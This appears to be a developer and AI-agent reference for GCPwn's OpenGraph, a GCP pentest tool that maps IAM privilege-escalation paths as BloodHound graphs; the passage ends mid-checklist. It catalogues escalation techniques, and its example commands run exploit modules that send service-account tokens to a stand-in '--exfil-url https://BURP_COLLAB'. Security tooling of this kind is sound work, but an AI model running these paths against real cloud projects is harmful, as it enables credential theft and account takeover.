# OpenGraph — AI Agent Reference

**Who this page is for:** AI assistants and new contributors being pointed at this page to understand how GCPwn's OpenGraph works. Every major concept, correct graph shape, field semantic, and authoring invariant is here. Read this before touching any OpenGraph code or rule files.

---

## TL;DR — The 10 Things You Must Know

1. **IAM bindings are nodes, not edges.** Every attack path goes `principal → binding-node → target`, never directly `principal → target`.
2. **Single-perm rules:** `principal -[HAS_IAM_BINDING]→ GCPIamSimpleBinding -[RULE_NAME]→ target`. No intermediate capability. No actAs. Straight to the target.
3. **Combo rules (via=capability):** `principal -[HAS_COMBO_BINDING]→ GCPIamMultiBinding -[RULE_NAME]→ GCPIamCapability -[RULE_NAME]→ target SA`. Use when the attacker CREATEs a resource that does not exist yet.
4. **Combo rules (via=resource):** `principal -[HAS_COMBO_BINDING]→ GCPIamMultiBinding -[RULE_NAME]→ real-resource-node -[RULE_NAME]→ target SA`. Use when the attacker UPDATEs an existing enumerated resource.
5. **`via` is combo-only.** Single-perm rules never have `via`. Adding it to a single-perm rule is an error.
6. **The edge kind for every hop is the rule name (SCREAMING_SNAKE_CASE).** Rules have no `edge_type` field. The `edge` field in a combo rule sets the hop edge kind and equals the rule name by convention. The terminal edge (intermediate → target SA) also equals the rule name.
7. **`RunsAs` edges (Compute/Cloud Run/Cloud Function → SA) are independent topology edges.** They are NOT traversed during combo path resolution. Combo rules reach the SA via the `act_as` group match, not via `RunsAs`.
8. **`GCPIamCapability` is an intermediate hop node, not a binding node.** It appears only inside combo chains (via=capability). The two binding node kinds are `GCPIamSimpleBinding` (single-perm) and `GCPIamMultiBinding` (combo).
9. **setIamPolicy rules target the SCOPE NODE, not service accounts.** `CAN_MODIFY_PROJECT_IAM` → `GCPProject` node. `CAN_MODIFY_FOLDER_IAM` → `GCPFolder` node. `CAN_MODIFY_ORG_IAM` → `GCPOrganization` node.
10. **The rule file is `gcpwn/mappings/og_defined_edges.json`, organized by category keys.** Top-level keys: `_schema`, `priv_escalation`, `sensitive_resource_access`, `storage_read_access`, `collapsed_role_edges`. There is no `"rules"` key. A rule is single-perm if it has `permissions` but no `requires`. It is combo if it has `requires` + `act_as`.

---

## Graph Model

GCPwn builds a BloodHound-compatible attack graph from GCP IAM data. Every node is a concrete or synthetic GCP entity. Edges are directional relationships.

### Core Design Principle

**IAM bindings are nodes.** Never draw an edge directly from a principal to a resource. The binding node carries scope, role, conditions, and permission evidence. Multiple principals reaching the same resource through different binding nodes is valid and expected.

### Graph Stages

| Stage | File | Purpose |
| --- | --- | --- |
| Stage 1 | `stage_1_principals.py` | Seed identity nodes (users, groups, SAs) and membership edges |
| Stage 2 | `stage_2_policy_bindings.py` + helpers | IAM policy bindings → binding nodes and dangerous-rule edges |
| Stage 3 | `stage_3_inferred_permissions.py` | Inferred/implied permissions (replays dangerous rules over implied grants) |
| Stage 4 | `stage_4_resource_expansion.py` | Resource topology, `ExistsInProject`, `RunsAs`, WIF pool/provider edges |
| Stage 5 | `stage_5_allowlist_trim.py` | Prune low-signal islands (skipped when `--include-all`) |

---

## Node Kinds

### Identity / Principal Nodes

| Node Kind | Principal token | Notes |
| --- | --- | --- |
| `GoogleUser` | `user:<email>` | From Workspace enumeration or IAM binding data |
| `GoogleGroup` | `group:<email>` | From Workspace enumeration or IAM binding data |
| `GoogleWorkspaceTenant` | `workspace_tenant:<customer>` | Hub node for DWD connections |
| `PrincipalsInOrg` | `principals_in_org:<customer>` | Any authenticated Workspace user in the tenant |
| `GCPServiceAccount` | `serviceAccount:<email>` | IAM SA; also the target node for combo rules |
| `GCPDomainPrincipal` | `domain:<domain>` | Domain principal |
| `GCPAllUsers` | `allUsers` | Public/unauthenticated access |
| `GCPAllAuthenticatedUsers` | `allAuthenticatedUsers` | Any Google-authenticated user |
| `GCPPrincipalSet` | `principalSet://...` | WIF group/attribute/wildcard, CRM SA sets |
| `GCPPrincipal` | `principal://...` (fallback) | Upgraded to specific kind when prefix is learned |

### IAM Structure Nodes

| Node Kind | When used |
| --- | --- |
| `GCPIamSimpleBinding` | **Binding node for single-perm rules and simple multi-perm rules.** One grant satisfies the path. |
| `GCPIamMultiBinding` | **Binding node for combo rules.** Two or more distinct grants combine to satisfy the rule. |
| `GCPIamCapability` | **Intermediate hop node for `via=capability` combo rules only.** Represents the potential to CREATE a resource. NOT a binding node. |

### Resource Nodes

`GCPProject`, `GCPFolder`, `GCPOrganization`, `GCPComputeInstance`, `GCPCloudFunction`, `GCPCloudRunService`, `GCPCloudRunJob`, `GCPBucket`, `GCPSecret`, `GCPServiceAccountKey`, `GCPWorkloadIdentityPool`, `GCPWorkloadIdentityProvider`, and many others. Full list in [OpenGraph - Node/Edge Tables](OpenGraph-Node-Edge-Tables).

---

## Edge Kinds (Non-Rule)

These structural edge kinds are emitted by the pipeline stages. They use camelCase (not rule-name SCREAMING_SNAKE_CASE).

| Edge Kind | Meaning |
| --- | --- |
| `HAS_IAM_BINDING` | Principal contributes to a `GCPIamSimpleBinding` node |
| `HAS_COMBO_BINDING` | Principal contributes to a `GCPIamMultiBinding` node |
| `HasImpliedPermissions` | Principal contributes to an inferred-permission binding node (stage 3) |
| `POLICY_BINDINGS` | Binding node to target for non-dangerous bindings (`--include-all` mode) |
| `ROLE_OWNER` | Collapsed edge for `roles/owner` grants (replaces many individual dangerous-rule edges) |
| `ROLE_EDITOR` | Collapsed edge for `roles/editor` grants |
| `RunsAs` | Topology edge: Compute instance / Cloud Run service / Cloud Run job / Cloud Function → attached SA. Emitted in stage 4. **Not traversed during combo path resolution.** |
| `ExistsInProject` | Resource node → project (structural topology) |
| `ServiceAccountKeyFor` | SA key → SA |
| `MemberOfPrincipalSet` | SA → CRM principal set membership node |
| `IdentityProviderInPool` | WIF provider → pool |
| `FederatedPrincipalInPool` | WIF principal/principal-set → pool |
| `CanFederateWith` | No-condition external identity source → WIF provider |
| `MemberOf` | Principal → Google Group |
| `InDomain` | Principal → `GCPDomainPrincipal` node by email suffix |
| `CanImpersonate` | Workspace super-admin → every Workspace user |
| `CanResetPassword` | Workspace super-admin → every Workspace user |
| `DomainWideDelegateTo` | DWD SA → every Workspace user in the tenant |
| `DelegatesInto` | DWD SA → `GoogleWorkspaceTenant` hub |
| `WorkspaceMember` | Workspace user → `GoogleWorkspaceTenant` hub |
| `CanJoin` | Public/org-domain → self-join-open group |
| `CanRead` | `GCPAllUsers` → public Drive file |

---

## Rule File Architecture

**File:** `gcpwn/mappings/og_defined_edges.json`

**Top-level keys:**

```json
{
  "_schema": { ... },
  "priv_escalation": { "RULE_NAME": { ... }, ... },
  "sensitive_resource_access": { "RULE_NAME": { ... }, ... },
  "storage_read_access": { "RULE_NAME": { ... }, ... },
  "collapsed_role_edges": { ... }
}
```

Rules are organized by category, not by a flat `"rules"` dict. The loader splits single-perm from combo rules by checking for the `requires` key:
- No `requires` → single-permission rule
- Has `requires` → combo rule

Default categories loaded: `priv_escalation` and `sensitive_resource_access`. The `storage_read_access` category requires `--edge-categories storage_read_access` or `--edge-categories all`.

---

## Single-Permission Rules

### What They Are

A single-perm rule fires when one binding grants one IAM permission. No multi-role combination needed.

### JSON Field Reference

| Field | Required | Description |
| --- | --- | --- |
| `permissions` | Yes | List of one permission (or `permission` singular, accepted) |
| `on` | Recommended | Resource type the permission scopes against (e.g. `"service-account"`, `"computeinstance"`). If absent, the binding's scope IS the target (used for project/folder/org setIamPolicy rules). |
| `description` | Recommended | Human-readable description, preserved in edge properties |
| `example_command` | Recommended | GCPwn exploit command |
| `include_all_only` | Optional | Set `true` to suppress unless `--include-all` is passed |

**NOT in single-perm rules:** `via`, `requires`, `act_as`, `edge`. These are combo-only.

**There is no `edge_type` field in any single-perm rule.** The emitted edge kind equals the rule name.

### Graph Shape

```
user:alice@example.com
  -[HAS_IAM_BINDING]->
GCPIamSimpleBinding: roles/iam.serviceAccountTokenCreator@service-account:sa@example-project.iam.gserviceaccount.com
  -[CAN_CREATE_SA_ACCESS_TOKEN]->
GCPServiceAccount: sa@example-project.iam.gserviceaccount.com
```

### Correct Example (CAN_CREATE_SA_ACCESS_TOKEN)

```json
"CAN_CREATE_SA_ACCESS_TOKEN": {
  "permissions": ["iam.serviceAccounts.getAccessToken"],
  "on": "service-account",
  "description": "Generate an OAuth2 access token for the target SA via the IAM Credentials API.",
  "example_command": "modules exploit_generate_access_token --target-sa {target_sa} --project-id {project_id}"
}
```

### No-on-field Example (CAN_MODIFY_PROJECT_IAM)

```json
"CAN_MODIFY_PROJECT_IAM": {
  "permissions": ["resourcemanager.projects.setIamPolicy"],
  "description": "Set the IAM policy on a project, enabling arbitrary role grants.",
  "example_command": "gcloud projects set-iam-policy {project_id} policy.json"
}
```

No `on` field → the binding's own scope is the target. A project-level binding → `GCPProject` node. A folder-level binding → `GCPFolder` node.

### Complete Single-Permission Rule Inventory

Rules marked *(include-all only)* are suppressed in default output.

**priv_escalation category** (default):

| Edge Kind (= Rule Name) | Permission | Gated |
| --- | --- | --- |
| `CAN_MODIFY_PROJECT_IAM` | `resourcemanager.projects.setIamPolicy` | default |
| `CAN_MODIFY_FOLDER_IAM` | `resourcemanager.folders.setIamPolicy` | default |
| `CAN_MODIFY_ORG_IAM` | `resourcemanager.organizations.setIamPolicy` | default |
| `CAN_MODIFY_SA_IAM` | `iam.serviceAccounts.setIamPolicy` | default |
| `CAN_MODIFY_COMPUTE_INSTANCE_IAM` | `compute.instances.setIamPolicy` | default |
| `CAN_MODIFY_CLOUD_RUN_FUNCTION_IAM` | `cloudfunctions.functions.setIamPolicy` | default |
| `CAN_MODIFY_SECRET_MANAGER_SECRET_IAM` | `secretmanager.secrets.setIamPolicy` | default |
| `CAN_IMPERSONATE_SA` | `iam.serviceAccounts.implicitDelegation` | default |
| `CAN_CREATE_SA_ACCESS_TOKEN` | `iam.serviceAccounts.getAccessToken` | default |
| `CAN_SIGN_JWT_AS_SA` | `iam.serviceAccounts.signJwt` | default |
| `CAN_SIGN_BLOB_AS_SA` | `iam.serviceAccounts.signBlob` | default |
| `CAN_CREATE_SA_OIDC_TOKEN` | `iam.serviceAccounts.getOpenIdToken` | `--include-all` only |
| `CAN_CREATE_SA_KEY` | `iam.serviceAccountKeys.create` | default |
| `CAN_CREATE_SA_HMAC_KEY` | `storage.hmacKeys.create` | `--include-all` only |
| `CAN_CREATE_CLOUDBUILD_DEFAULT_IDENTITY` | `cloudbuild.builds.create` | default |

**sensitive_resource_access category** (default):

| Edge Kind (= Rule Name) | Permission | Gated |
| --- | --- | --- |
| `CAN_READ_SECRET_DATA` | `secretmanager.versions.access` | default |

**storage_read_access category** (opt-in):

| Edge Kind (= Rule Name) | Permission | Gated |
| --- | --- | --- |
| `CAN_READ_STORAGE_OBJECT` | `storage.objects.get` | `--edge-categories storage_read_access` or `all` |

---

## Combo Rules — Two Variants

Combo rules require permissions from multiple distinct IAM bindings. The attacker needs `actAs` on a target SA PLUS some resource-level capability.

### Key: Both Hops Use the Rule Name

In `og_defined_edges.json` schema v3, combo rules have an `edge` field set to the rule name, and no `edge_type` field. The parser falls back to the rule name for the terminal edge when `edge_type` is absent. Result: **both the hop edge and the terminal edge emit the rule name as the edge kind.**

```
GCPIamMultiBinding -[RULE_NAME]-> GCPIamCapability -[RULE_NAME]-> target SA
```

### Compact JSON Form (What You Write)

```json
"RULE_NAME": {
  "requires": [
    { "permissions": [...], "on": "<resource_token>", "status_in": [...] }
  ],
  "act_as": { "permissions": ["iam.serviceAccounts.actAs"], "on": "service-account" },
  "edge": "RULE_NAME",
  "via": "capability | resource",
  "same_project_sa_required": true,
  "description": "...",
  "example_command": "..."
}
```

### Combo Field Reference

| Field | Required | Description |
| --- | --- | --- |
| `requires` | Yes | List of permission-group objects. Each group specifies `permissions`, optional `on` (resource type the permissions scoped against), optional `status_in` (filter by resource status, e.g. `["RUNNING"]`) |
| `act_as` | Yes | The `actAs` permission group. Always `{ "permissions": ["iam.serviceAccounts.actAs"], "on": "service-account" }` |
| `edge` | Yes | The edge kind emitted from `GCPIamMultiBinding` to the **intermediate** hop node (capability or resource). Set to the rule name by convention. |
| `via` | Yes | `"capability"` if the intermediate node is synthetic (CREATE path). `"resource"` if the intermediate node is an existing enumerated resource (UPDATE/existing path). |
| `same_project_sa_required` | Optional | Default `true`. Set `false` to allow cross-project SA targets (must also pass `--cross-sa-project-allowed`). |
| `description` | Recommended | Human-readable description |
| `example_command` | Recommended | GCPwn exploit command |

**There is no `edge_type` field in any current combo rule.** The terminal edge from the intermediate node to the target SA defaults to the rule name when `edge_type` is absent.

---

## Combo Rules — via=capability (CREATE Paths)

Use `via=capability` when the attack requires **creating a new resource** that does not yet exist. The intermediate `GCPIamCapability` node represents the *potential* to perform that creation.

### Graph Shape

```
attacker
  -[HAS_COMBO_BINDING]->
GCPIamMultiBinding: CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA@project:example-project
  -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]->
GCPIamCapability: CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA@project:example-project
  -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]->
GCPServiceAccount: target-sa@example-project.iam.gserviceaccount.com
```

### Correct Example (CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA)

```json
"CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA": {
  "requires": [
    {
      "permissions": [
        "cloudfunctions.functions.create",
        "cloudfunctions.functions.sourceCodeSet"
      ],
      "on": "cloudfunction"
    },
    {
      "permissions": ["cloudfunctions.functions.call"],
      "on": "cloudfunction"
    }
  ],
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "edge": "CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA",
  "via": "capability",
  "same_project_sa_required": true,
  "description": "Deploy a new Cloud Function bound to the target SA and invoke it to exfiltrate the SA's OAuth token.",
  "example_command": "modules exploit_cloudfunctions_function_as_sa --project-id {project_id} --target-sa {target_sa} --create --exfil-url https://BURP_COLLAB"
}
```

Note: the `requires` list has TWO groups (create+sourceCodeSet, then call). Multiple groups combine — all must be satisfied.

---

## GCPIamCapability Node Identity

Each `GCPIamCapability` node is keyed on `(rule_name, scope_token, hop_id, contributing_binding_id)`. This makes every combo binding's capability node **unique to that binding**. A principal's capability node leads only to the SAs reachable by that principal's own `actAs` scope — no cross-principal target accumulation.

**Concretely:** if principal A has `cloudfunctions.admin + actAs on SA-X` and principal B has similar permissions on SA-Y, they each get their own `GCPIamCapability` node:

```
# Principal A
A -[HAS_COMBO_BINDING]-> combo_A -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> cap_A -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> SA-X

# Principal B
B -[HAS_COMBO_BINDING]-> combo_B -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> cap_B -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> SA-Y
```

There is no shared capability node. A's path does not extend to SA-Y. B's path does not extend to SA-X.

**Exception — project-level actAs:** If a principal has `iam.serviceAccounts.actAs` at project scope (e.g. `roles/iam.serviceAccountUser` granted at the project), their one binding covers all SAs in the project. That principal's capability node will have terminal edges to every enumerated SA in the project — this is correct, because they genuinely can target any of them.

### Contrast with via=resource

For `via=resource` rules, the intermediate node is a **real enumerated resource** (a specific Compute instance or Cloud Tasks queue). That node **is** shared across multiple combo bindings — any principal who can affect that resource appears in its attack graph, which is intentional. The SA target comes from `act_as` group matching (same as capability rules), but the intermediate resource is fixed: it is the same physical object regardless of which principal exploits it.

```
# Both principals can target the same compute instance
combo_A -[RESET_COMPUTE_STARTUP_SA]-> computeinstance:vm-X (shared node)
combo_B -[RESET_COMPUTE_STARTUP_SA]-> computeinstance:vm-X (same node)
```

| Intermediate node type | Shared across principals? | Why |
| --- | --- | --- |
| `GCPIamCapability` (via=capability) | No — unique per combo binding | Attacker chooses which SA to bind at create time; cross-principal sharing would produce false paths |
| Real resource node (via=resource) | Yes — resource is the same object | Multiple attackers can exploit the same existing resource; each reaches the SA they have actAs on |

---

## Combo Rules — via=resource (UPDATE/Existing Paths)

Use `via=resource` when the attack targets an **already-existing enumerated resource** (Compute instance, Cloud Tasks queue, etc.). The intermediate node is a real resource discovered during scanning.

### Graph Shape

```
attacker
  -[HAS_COMBO_BINDING]->
GCPIamMultiBinding: RESET_COMPUTE_STARTUP_SA@project:example-project
  -[RESET_COMPUTE_STARTUP_SA]->
GCPComputeInstance: projects/example-project/zones/us-central1-a/instances/vm-1
  -[RESET_COMPUTE_STARTUP_SA]->
GCPServiceAccount: worker-sa@example-project.iam.gserviceaccount.com
```

The terminal edge source is the **real resource node**, not the `GCPIamMultiBinding`. The target SA comes from the `act_as` group matching.

### Correct Example (RESET_COMPUTE_STARTUP_SA)

```json
"RESET_COMPUTE_STARTUP_SA": {
  "requires": [
    {
      "permissions": [
        "compute.instances.get",
        "compute.instances.setMetadata",
        "compute.instances.reset"
      ],
      "on": "computeinstance",
      "status_in": ["RUNNING"]
    }
  ],
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "edge": "RESET_COMPUTE_STARTUP_SA",
  "via": "resource",
  "description": "Inject a startup script into a RUNNING Compute Engine instance and reset it to execute code as the instance's attached service account.",
  "example_command": "modules exploit_compute_instance_as_sa --project-id {project_id} --instance-name {target_resource} --exfil-url https://BURP_COLLAB --mode startup-script"
}
```

### Critical: the `on` Field Is Mandatory for via=resource

The `requires` group **MUST include `on: "<resource_token>"`**. Without it, the `hop_selector` is empty and the intermediate node resolves to the project scope instead of the actual resource. The rule fires but points at the wrong node.

Supported `on` tokens for current `via=resource` rules:
- `computeinstance` — three rules (RESET/START/IAP_TUNNEL); stage 4 emits `RunsAs` edges for compute
- `cloudtasksqueue` — one rule (`CREATE_CLOUDTASKS_TASK_ON_EXISTING_QUEUE_AS_SA`); the SA target comes from the `act_as` group match, not `RunsAs`

If adding a `via=resource` rule whose intermediate resource carries an SA identity (e.g. a VM that runs as an SA), also add `RunsAs` edge emission in `stage_4_resource_expansion.py` so the topology edge appears in the graph. Resources whose SA target is determined purely by the attacker's `actAs` permission (like Cloud Tasks queue + HTTP task) do not require `RunsAs` edges.

---

## Stage 4: RunsAs Edges — What They Are and Are Not

Stage 4 (`stage_4_resource_expansion.py`) emits structural topology edges:

```
GCPComputeInstance  -[RunsAs]-> GCPServiceAccount
GCPCloudRunService  -[RunsAs]-> GCPServiceAccount
GCPCloudRunJob      -[RunsAs]-> GCPServiceAccount
GCPCloudFunction    -[RunsAs]-> GCPServiceAccount
```

**What RunsAs edges ARE:** BloodHound graph topology showing which SA a runtime resource executes as. Useful for manual attack-path tracing and for understanding what SAs are reachable via runtime compromise.

**What RunsAs edges ARE NOT:** `RunsAs` edges are NOT traversed during combo rule resolution in stage 2. The terminal edge in a `via=resource` combo path connects to the SA from the **`act_as` group match** (SAs the attacker has `iam.serviceAccounts.actAs` on), not by following `RunsAs` edges.

The relationship between the two:
- The `requires` group selects the intermediate resource (e.g. a RUNNING compute instance)
- The `act_as` group selects the target SA (e.g. a SA the attacker has actAs on)
- In practice: to RESET a VM that runs as SA `X`, GCP requires `actAs` on SA `X`. So the attacker's `actAs` permission and the VM's `RunsAs` SA are the same entity — but they are matched independently through their respective permission groups, not by traversal.

---

## Complete Combo Rule Inventory

### via=capability (CREATE paths) — 41 rules

| Edge Kind (= Rule Name) | Description |
| --- | --- |
| `INJECT_SSH_KEY_PROJECT_METADATA` | Inject SSH key via project-level common instance metadata → SSH any project VM |
| `CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA` | Create + invoke Cloud Function with attached SA |
| `UPDATE_AND_INVOKE_CLOUDFUNCTION_AS_SA` | Update + invoke existing Cloud Function to swap in malicious code (capability path) |
| `CREATE_CLOUDSCHEDULER_JOB_AS_SA` | Create Cloud Scheduler job bound to target SA |
| `CREATE_CLOUDBUILD_AS_SA` | Submit Cloud Build build pinned to target SA |
| `CREATE_CLOUDRUN_SERVICE_AS_SA` | Deploy Cloud Run service bound to target SA |
| `UPDATE_CLOUDRUN_SERVICE_AS_SA` | Update existing Cloud Run service to attach target SA + invoke (capability path) |
| `CREATE_CLOUDRUN_JOB_AS_SA` | Create Cloud Run job bound to target SA |
| `UPDATE_CLOUDRUN_JOB_AS_SA` | Update existing Cloud Run job to attach target SA + run (capability path) |
| `CREATE_CLOUDRUN_WORKERPOOL_AS_SA` | Create Cloud Run worker pool bound to target SA |
| `CREATE_CLOUDTASKS_TASK_AS_SA` | Enqueue Cloud Tasks task that runs as target SA (new queue) |
| `CREATE_CLOUDWORKFLOWS_EXECUTION_AS_SA` | Create Cloud Workflows execution as target SA |
| `CREATE_BATCH_JOB_AS_SA` | Submit Batch job bound to target SA |
| `CREATE_DATAPROC_BATCH_AS_SA` | Submit Dataproc Serverless batch bound to target SA |
| `CREATE_DATAPROC_WORKFLOW_TEMPLATE_AS_SA` | Instantiate Dataproc Workflow Template bound to target SA |
| `CREATE_DATAFLOW_JOB_AS_SA` | Launch Dataflow streaming/batch job bound to target SA |
| `CREATE_DATAFLOW_DATAPIPELINE_AS_SA` | Create + trigger Dataflow Data Pipeline bound to target SA |
| `CREATE_DATAPLEX_TASK_AS_SA` | Create Dataplex Spark task bound to target SA |
| `CREATE_VERTEX_CUSTOM_JOB_AS_SA` | Submit Vertex AI Custom Training job bound to target SA |
| `CREATE_VERTEX_PIPELINE_JOB_AS_SA` | Run Vertex AI Pipeline bound to target SA |
| `CREATE_VERTEX_REASONING_ENGINE_AS_SA` | Deploy Vertex AI Reasoning Engine bound to target SA |
| `CREATE_VERTEX_ENDPOINT_AS_SA` | Deploy model to Vertex AI Endpoint bound to target SA |
| `CREATE_APPENGINE_VERSION_AS_SA` | Deploy App Engine version bound to target SA |
| `UPDATE_APPENGINE_APPLICATION_AS_SA` | PATCH App Engine application-level SA field to swap in target SA |
| `CREATE_COMPOSER_ENV_AS_SA` | Create Cloud Composer environment with target SA attached |
| `CREATE_APP_INTEGRATION_AS_SA` | Create Application Integration workflow that runs as target SA |
| `CREATE_FIREBASE_BACKEND_AS_SA` | Create Firebase App Hosting backend bound to target SA |
| `CREATE_WORKBENCH_INSTANCE_AS_SA` | Create Vertex AI Workbench instance with target SA attached |
| `CREATE_NOTEBOOKS_EXECUTION_AS_SA` | Submit Notebooks execution bound to target SA |
| `CREATE_TPU_NODE_AS_SA` | Create TPU node with target SA attached |
| `CREATE_WORKSTATION_AS_SA` | Create Cloud Workstation with target SA in startup script |
| `CREATE_DATAFUSION_INSTANCE_AS_SA` | Create Cloud Data Fusion instance with target SA as Dataproc SA |
| `CREATE_CLOUDDEPLOY_RELEASE_AS_SA` | Create Cloud Deploy release that executes as target SA |
| `CREATE_DEPLOYMENTMANAGER_DEPLOYMENT_AS_SA` | Create Deployment Manager deployment that runs as target SA |
| `CREATE_INFRAMANAGER_DEPLOYMENT_AS_SA` | Create Infrastructure Manager deployment bound to target SA |
| `CREATE_VMMIGRATION_IMAGE_IMPORT_AS_SA` | Create VM Migration image import job bound to target SA |
| `CREATE_VMMIGRATION_MIGRATING_VM_AS_SA` | Create migrating VM resource bound to target SA |
| `CONFIGURE_WORKLOAD_IDENTITY_IMPERSONATION` | Create WIF pool + provider to map attacker-controlled external identity to target SA |
| `CREATE_CLOUDBUILD_TRIGGER_AS_SA` | Create Cloud Build trigger that runs as target SA |
| `CREATE_APIGATEWAY_OIDC_AS_SA` | Create API Gateway with OIDC SA binding to target SA |

### via=resource (UPDATE/existing paths) — 4 rules

| Edge Kind (= Rule Name) | Intermediate Resource | Description |
| --- | --- | --- |
| `RESET_COMPUTE_STARTUP_SA` | `computeinstance` (RUNNING) | Inject startup script + reset RUNNING VM |
| `START_COMPUTE_STARTUP_SA` | `computeinstance` (STOPPED) | Inject startup script + start STOPPED VM |
| `IAP_TUNNEL_TO_VM_SA` | `computeinstance` (RUNNING) | IAP-tunnel into RUNNING VM + steal SA token |
| `CREATE_CLOUDTASKS_TASK_ON_EXISTING_QUEUE_AS_SA` | `cloudtasksqueue` | Enqueue a task on an existing Cloud Tasks queue that runs as target SA |

---

## Key Rules

1. **`GCPIamCapability` is a combo-only construct.** It appears only in `via=capability` paths as the intermediate hop node. Single-perm rules go directly from `GCPIamSimpleBinding` to the target.
2. **`via` is a combo-only field.** A `via` field on a single-perm rule is ignored by the parser.
3. **`via=resource` requires `on` in every `requires` group.** Without it, `hop_selector` is empty and the intermediate node resolves to the project scope instead of the target resource.
4. **No rule has an `edge_type` field.** The edge kind for both hops in a combo rule equals the rule name. The parser defaults to the rule name when `edge_type` is absent.
5. **`setIamPolicy` rules target scope nodes, not SA nodes.** `CAN_MODIFY_PROJECT_IAM` → `GCPProject`. `CAN_MODIFY_FOLDER_IAM` → `GCPFolder`. `CAN_MODIFY_ORG_IAM` → `GCPOrganization`.
6. **`RunsAs` edge resolution and combo `act_as` resolution are independent.** The `act_as` group provides SA targets directly from IAM permission matches. `RunsAs` edges are topology edges in the final graph.
7. **New `via=resource` resource types need `RunsAs` emission in stage 4.** Add a `_add_<resource>_runs_as_edges()` function and call it from `stage_4_resource_expansion.py`.
8. **`CAN_READ_SECRET_DATA` is in `sensitive_resource_access`, not `priv_escalation`.** Both categories are loaded by default; omitting `--edge-categories` includes both.

---

## include_all_only Gating

Rules with `"include_all_only": true` are suppressed in default output. They only fire when the user passes `--include-all`.

**Use `include_all_only: true` for:**
- Credentials that are scoped too narrowly to be a full GCP API token (OIDC tokens are audience-scoped; HMAC keys are Storage XML API only)
- Escalation paths requiring uncommon conditions
- High-noise low-signal rules

**Default rules (no gating):** Rules that produce a full GCP OAuth2 access token, including `getAccessToken`, `signJwt`/`signBlob`-to-access-token exchange, Cloud Function/Cloud Run invocation, Cloud Build execution, and all CREATE-resource paths.

**Currently gated rules:** `CAN_CREATE_SA_OIDC_TOKEN`, `CAN_CREATE_SA_HMAC_KEY`

---

## Inheritance and Ancestor Fan-Out

**Without `--expand-inherited`:** A binding at `folder:F` creates one binding node for `folder:F`. Dangerous-rule edges fire against that folder scope only.

**With `--expand-inherited`:** A binding at `folder:F` fans down to every descendant project and resource. Each descendant binding node gets a `#src:<original-scope>` provenance suffix in its ID. Inherited nodes are distinct from direct bindings.

| Scope of original binding | Without `--expand-inherited` | With `--expand-inherited` |
| --- | --- | --- |
| `organizations/ORG_ID` | One node at the org | Fans to all folders, projects, resources in the org |
| `folders/FOLDER_ID` | One node at the folder | Fans to all child projects and resources |
| `projects/PROJECT_ID` | One node at the project | No change (project is the leaf of inheritance) |

`--expand-inherited` also affects `setIamPolicy` rules. An org-level `CAN_MODIFY_FOLDER_IAM` binding becomes a `CAN_MODIFY_FOLDER_IAM` edge to every folder in the org (not just the org node).

---

## Collapsed Role Edges

For `roles/owner` and `roles/editor` grants, individual dangerous-rule edges collapse into a single high-signal edge per path:
- `roles/owner` → `ROLE_OWNER`
- `roles/editor` → `ROLE_EDITOR`

The collapsed edge carries edge properties: `dangerous_rule_names`, `dangerous_edge_types`, `dangerous_rule_descriptions`.

**Combo rules are EXEMPT from collapse.** `ROLE_OWNER` never replaces a `CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA` or `RESET_COMPUTE_STARTUP_SA` edge. Combo paths remain visible even when the grant source is `roles/owner`.

---

## actAs Fan-Out: SA-Level vs Project-Level Bindings

The `iam.serviceAccounts.actAs` permission can be granted at different scopes. This determines how many SAs the combo rule fans out to.

**SA-level binding** (on a specific `serviceAccount:<email>`):
- Only that one SA is a valid `act_as` target
- Graph: one combo binding → one SA
- Example: `roles/iam.serviceAccountUser` granted on `sa@example-project.iam.gserviceaccount.com`

**Project-level binding** (on `projects/<ID>`):
- ALL SAs in the project are valid `act_as` targets
- Graph: one combo binding → N SA targets (one per enumerated SA in the project)
- Example: `roles/iam.serviceAccountUser` granted on `projects/example-project`

**Cross-project SA** (SA in a different project than the resource):
- Blocked by default (`same_project_sa_required: true` / `same_project_required: true`)
- Override: `--cross-sa-project-allowed <project_ids>` — enable only for projects where `iam.disableCrossProjectServiceAccountUsage` is confirmed disabled

---

## setIamPolicy Target Resolution

Rules for `setIamPolicy` permissions have **no `on` field**. The binding's own scope is the target.

| Rule | Binding scope | Graph target node |
| --- | --- | --- |
| `CAN_MODIFY_PROJECT_IAM` | Any project binding | `GCPProject` |
| `CAN_MODIFY_FOLDER_IAM` | Any folder binding | `GCPFolder` |
| `CAN_MODIFY_ORG_IAM` | Any org binding | `GCPOrganization` |
| `CAN_MODIFY_SA_IAM` | Project or SA binding | `GCPServiceAccount` (the SA itself) |
| `CAN_MODIFY_COMPUTE_INSTANCE_IAM` | Project or instance binding | `GCPComputeInstance` |
| `CAN_MODIFY_CLOUD_RUN_FUNCTION_IAM` | Project or function binding | `GCPCloudFunction` |
| `CAN_MODIFY_SECRET_MANAGER_SECRET_IAM` | Project or secret binding | `GCPSecret` |

`CAN_MODIFY_PROJECT_IAM` → `GCPProject`. The `GCPProject` node means "you can modify who has access to this project," which is an escalation path because you can grant yourself or others any role. It does NOT mean you already own a SA. Do not confuse "can modify project IAM" with "can impersonate a SA."

---

## Adding a New PE Rule — Checklist

### Step 1: Classify the rule type

| Signal | Rule type | `via` |
| --- | --- | --- |
| One permission → one edge → one target | Single-perm | (none) |
| Attacker CREATES a new resource + actAs | Combo | `capability` |
| Attacker UPDATES/uses an existing resource + actAs | Combo | `resource` |

### Step 2: Write the JSON

Add to the appropriate category (`priv_escalation` for SA impersonation and code-execution paths; `sensitive_resource_access` for data-read paths) in `og_defined_edges.json`.

Single-perm:
```json
"MY_NEW_RULE": {
  "permissions": ["some.service.permission"],
  "on": "resource-token",
  "description": "...",
  "example_command": "..."
}
```

Combo:
```json
